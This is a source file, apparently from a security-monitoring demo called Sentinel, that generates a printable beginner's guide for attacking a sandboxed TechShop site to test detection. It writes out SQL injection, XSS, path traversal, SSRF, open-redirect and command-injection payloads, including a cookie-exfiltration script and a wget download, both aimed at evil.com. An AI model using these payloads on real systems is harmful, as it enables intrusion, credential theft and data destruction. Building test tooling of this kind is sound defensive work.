import { useState } from 'react';

export default function AttackGuidePDF() {
  const generatePDF = () => {
    const content = `
<!DOCTYPE html>
<html>
<head>
<style>
  @page { margin: 40px; }
  body { font-family: Arial, sans-serif; color: #1e293b; line-height: 1.6; }
  h1 { color: #4f46e5; font-size: 28px; text-align: center; margin-bottom: 5px; }
  .subtitle { text-align: center; color: #64748b; font-size: 14px; margin-bottom: 30px; }
  h2 { color: #0f172a; font-size: 20px; margin-top: 30px; border-bottom: 2px solid #e2e8f0; padding-bottom: 5px; }
  h3 { color: #4f46e5; font-size: 16px; margin-top: 20px; }
  .step { background: #f8fafc; border-left: 4px solid #4f46e5; padding: 12px 16px; margin: 10px 0; border-radius: 0 8px 8px 0; }
  .payload { background: #1e293b; color: #22d3ee; padding: 10px 14px; border-radius: 8px; font-family: monospace; font-size: 13px; margin: 8px 0; word-break: break-all; }
  .warning { background: #fef3c7; border-left: 4px solid #f59e0b; padding: 12px 16px; margin: 10px 0; border-radius: 0 8px 8px 0; }
  .tip { background: #ecfdf5; border-left: 4px solid #22c55e; padding: 12px 16px; margin: 10px 0; border-radius: 0 8px 8px 0; }
  .attack-card { border: 1px solid #e2e8f0; border-radius: 12px; padding: 20px; margin: 15px 0; page-break-inside: avoid; }
  .severity { display: inline-block; padding: 2px 8px; border-radius: 4px; font-size: 11px; font-weight: bold; }
  .critical { background: #fee2e2; color: #dc2626; }
  .high { background: #ffedd5; color: #ea580c; }
  .medium { background: #fef9c3; color: #ca8a04; }
  .emoji { font-size: 20px; }
  table { width: 100%; border-collapse: collapse; margin: 15px 0; }
  th { background: #4f46e5; color: white; padding: 10px; text-align: left; }
  td { padding: 10px; border-bottom: 1px solid #e2e8f0; }
  .footer { text-align: center; color: #94a3b8; font-size: 11px; margin-top: 40px; border-top: 1px solid #e2e8f0; padding-top: 15px; }
  .checklist { list-style: none; padding: 0; }
  .checklist li { padding: 5px 0; }
  .checklist li::before { content: "☐ "; font-size: 16px; }
  .page-break { page-break-before: always; }
</style>
</head>
<body>

<h1>🛡️ Sentinel Attack Testing Guide</h1>
<p class="subtitle">A Simple Guide to Test TechShop's Vulnerabilities — Written for Everyone!</p>

<div class="warning">
  <strong>⚠️ IMPORTANT — Read First!</strong><br>
  This guide is ONLY for testing the TechShop demo website inside Sentinel.<br>
  Never use these techniques on real websites — that's illegal! 🚫
</div>

<div class="tip">
  <strong>🟢 Before You Start:</strong><br>
  1. Go to Sentinel Dashboard (the main page)<br>
  2. Click the <strong>"Start Monitoring"</strong> button so it turns green<br>
  3. Then open TechShop by clicking <strong>"Test Website ↗"</strong> in the sidebar<br>
  4. Now you're ready to attack! Come back to the dashboard to see detections.
</div>

<!-- ATTACK 1 -->
<div class="attack-card">
  <h2>🔴 Attack 1: SQL Injection (SQLi)</h2>
  <p><span class="severity critical">CRITICAL</span></p>
  <p><strong>What is it?</strong> Imagine a locked door that asks "What's the password?" — SQL injection is like saying a magic word that tricks the door into opening for everyone, not just you.</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Account tab → Username field</strong></div>
  
  <h3>What to type:</h3>
  <p>Try these one at a time in the Username box, then click "Sign In":</p>
  
  <div class="payload">admin' OR '1'='1</div>
  <p>👆 This tricks the system into thinking: "Is the password correct OR is 1 equal to 1?" Since 1 always equals 1, it lets you in!</p>
  
  <div class="payload">admin' OR 1=1--</div>
  <p>👆 The <code>--</code> at the end is like saying "ignore everything after this" — it skips the password check entirely!</p>
  
  <div class="payload">' UNION SELECT * FROM users--</div>
  <p>👆 This tries to steal ALL usernames and passwords from the database at once!</p>
  
  <div class="payload">admin'; DROP TABLE users;--</div>
  <p>👆 This is the scariest one — it tries to DELETE the entire users database! 💀</p>
  
  <h3>You can also try it in:</h3>
  <div class="step">The <strong>Search bar</strong> at the top of TechShop — type any SQL payload there and press Enter</div>
</div>

<!-- ATTACK 2 -->
<div class="attack-card">
  <h2>🟠 Attack 2: Cross-Site Scripting (XSS)</h2>
  <p><span class="severity high">HIGH</span></p>
  <p><strong>What is it?</strong> Imagine writing a note on a bulletin board, but instead of a normal message, you write instructions that make everyone's computer do something sneaky — like stealing their cookies (login info)!</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Blog tab → "Leave a Comment" box</strong></div>
  
  <h3>What to type:</h3>
  
  <div class="payload">&lt;script&gt;alert('hacked!')&lt;/script&gt;</div>
  <p>👆 The most basic XSS — makes a popup appear saying "hacked!" on everyone's screen</p>
  
  <div class="payload">&lt;script&gt;alert(document.cookie)&lt;/script&gt;</div>
  <p>👆 This steals the website's cookies — cookies contain your login session, so hackers can pretend to be you!</p>
  
  <div class="payload">&lt;img src=x onerror=alert('XSS')&gt;</div>
  <p>👆 Sneaky version! It pretends to load an image, but when it fails, it runs code instead. Harder to detect!</p>
  
  <div class="payload">&lt;script&gt;document.location='http://evil.com/'+document.cookie&lt;/script&gt;</div>
  <p>👆 This sends your cookies to a hacker's website — they can then log in as you! 😱</p>
  
  <h3>Also try in:</h3>
  <div class="step">The <strong>Search bar</strong> — type any XSS payload and press Enter</div>
</div>

<!-- ATTACK 3 -->
<div class="page-break"></div>
<div class="attack-card">
  <h2>🟡 Attack 3: Directory Traversal (Path Traversal)</h2>
  <p><span class="severity high">HIGH</span></p>
  <p><strong>What is it?</strong> Imagine you're allowed to look at photos in the "Vacation" folder on a computer. Directory traversal is like going "back, back, back" through folders until you find secret files you shouldn't see!</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Blog tab → "Download Resources" section</strong></div>
  
  <h3>What to click:</h3>
  <p>You'll see three download buttons. Click these:</p>
  
  <div class="payload">../../../etc/passwd</div>
  <p>👆 This goes "up, up, up" from the downloads folder and tries to read the server's password file — a classic hacker move!</p>
  
  <div class="payload">../../config/database.yml</div>
  <p>👆 This tries to find the database settings file — it would contain the database password! 🔑</p>
  
  <div class="payload">guide.pdf</div>
  <p>👆 This is a NORMAL download — Sentinel should NOT flag this as an attack. Good for testing!</p>
</div>

<!-- ATTACK 4 -->
<div class="attack-card">
  <h2>🔵 Attack 4: SSRF (Server-Side Request Forgery)</h2>
  <p><span class="severity high">HIGH</span></p>
  <p><strong>What is it?</strong> Imagine asking a librarian to get a book for you, but instead of a real book title, you ask them to go open the library's safe. The librarian trusts you and does it! That's SSRF — tricking the server into accessing things it shouldn't.</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Shop tab → "Product Preview from URL" box</strong></div>
  
  <h3>What to type:</h3>
  
  <div class="payload">http://169.254.169.254/latest/meta-data/</div>
  <p>👆 This is the #1 SSRF target! On Amazon AWS servers, this address gives you secret keys and passwords. It's like finding the master key! 🗝️</p>
  
  <div class="payload">http://127.0.0.1:6379/</div>
  <p>👆 127.0.0.1 means "this computer" — this tries to access a Redis database running on the same server. Hackers use this to steal cached data.</p>
  
  <div class="payload">http://localhost:3000/admin</div>
  <p>👆 Tries to access a hidden admin panel that's only available from inside the server</p>
</div>

<!-- ATTACK 5 -->
<div class="attack-card">
  <h2>🟣 Attack 5: Open Redirect</h2>
  <p><span class="severity medium">MEDIUM</span></p>
  <p><strong>What is it?</strong> Imagine a trusted sign at school that says "This way to the library →" but someone changed it to point to a stranger's van. Open redirect is when a trusted website sends you to a dangerous website instead!</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Account tab → "Quick Links" section</strong></div>
  
  <h3>What to click:</h3>
  <table>
    <tr><th>Button</th><th>What happens</th><th>Dangerous?</th></tr>
    <tr><td>Partner Site</td><td>Redirects to //evil.com</td><td>⚠️ YES — phishing!</td></tr>
    <tr><td>Help Center</td><td>Goes to help.example.com</td><td>✅ Safe</td></tr>
    <tr><td>Affiliate Portal</td><td>Redirects to //phishing-site.com/login</td><td>⚠️ YES — fake login page!</td></tr>
  </table>
</div>

<!-- ATTACK 6 -->
<div class="attack-card">
  <h2>⌨️ Attack 6: Command Injection</h2>
  <p><span class="severity critical">CRITICAL</span></p>
  <p><strong>What is it?</strong> Imagine telling a robot "Clean my room" but adding "...and also give me all the money in the safe." Command injection adds secret computer commands to normal requests!</p>
  
  <h3>Where to do it:</h3>
  <div class="step">Go to <strong>TechShop → Search bar</strong> (top of page)</div>
  
  <h3>What to type:</h3>
  
  <div class="payload">; cat /etc/passwd</div>
  <p>👆 The semicolon (;) means "also do this" — it reads the server's password file</p>
  
  <div class="payload">| ls -la /</div>
  <p>👆 The pipe (|) sends output to another command — this lists ALL files on the server</p>
  
  <div class="payload">&amp;&amp; wget http://evil.com/malware.sh</div>
  <p>👆 Downloads a virus from the internet onto the server! 🦠</p>
</div>

<!-- CHECKLIST -->
<div class="page-break"></div>
<h2>✅ Testing Checklist</h2>
<p>Print this page and check off each attack as you test it:</p>

<table>
  <tr><th>#</th><th>Attack</th><th>Where</th><th>Payload</th><th>Detected?</th></tr>
  <tr><td>1</td><td>SQL Injection</td><td>Account → Username</td><td>admin' OR '1'='1</td><td>☐</td></tr>
  <tr><td>2</td><td>SQL Injection</td><td>Search bar</td><td>' UNION SELECT * FROM users--</td><td>☐</td></tr>
  <tr><td>3</td><td>XSS</td><td>Blog → Comment</td><td>&lt;script&gt;alert('xss')&lt;/script&gt;</td><td>☐</td></tr>
  <tr><td>4</td><td>XSS (sneaky)</td><td>Blog → Comment</td><td>&lt;img src=x onerror=alert(1)&gt;</td><td>☐</td></tr>
  <tr><td>5</td><td>Path Traversal</td><td>Blog → Downloads</td><td>../../../etc/passwd</td><td>☐</td></tr>
  <tr><td>6</td><td>SSRF</td><td>Shop → URL Preview</td><td>http://169.254.169.254/</td><td>☐</td></tr>
  <tr><td>7</td><td>SSRF</td><td>Shop → URL Preview</td><td>http://127.0.0.1:6379/</td><td>☐</td></tr>
  <tr><td>8</td><td>Open Redirect</td><td>Account → Quick Links</td><td>Click "Partner Site"</td><td>☐</td></tr>
  <tr><td>9</td><td>Open Redirect</td><td>Account → Quick Links</td><td>Click "Affiliate Portal"</td><td>☐</td></tr>
  <tr><td>10</td><td>Command Injection</td><td>Search bar</td><td>; cat /etc/passwd</td><td>☐</td></tr>
  <tr><td>11</td><td>Command Injection</td><td>Search bar</td><td>&amp;&amp; wget evil.com/shell.sh</td><td>☐</td></tr>
  <tr><td>12</td><td>Safe search</td><td>Search bar</td><td>headphones</td><td>☐ (should NOT detect)</td></tr>
</table>

<div class="tip">
  <strong>💡 Pro Tip:</strong> After testing all attacks, go back to the Sentinel Dashboard.<br>
  You should see ALL your attacks listed in the "Recent Attacks" table, the charts should be updated, and the threat level should be HIGH or CRITICAL!
</div>

<div class="footer">
  <p>🛡️ Sentinel — Hybrid Security Framework</p>
  <p>This guide is for educational purposes only. Generated on ${new Date().toLocaleDateString('en-US', { year: 'numeric', month: 'long', day: 'numeric' })}</p>
</div>

</body>
</html>`;

    const printWindow = window.open('', '_blank');
    if (printWindow) {
      printWindow.document.write(content);
      printWindow.document.close();
      // Trigger print dialog which allows "Save as PDF"
      setTimeout(() => printWindow.print(), 500);
    }
  };

  return { generatePDF };
}
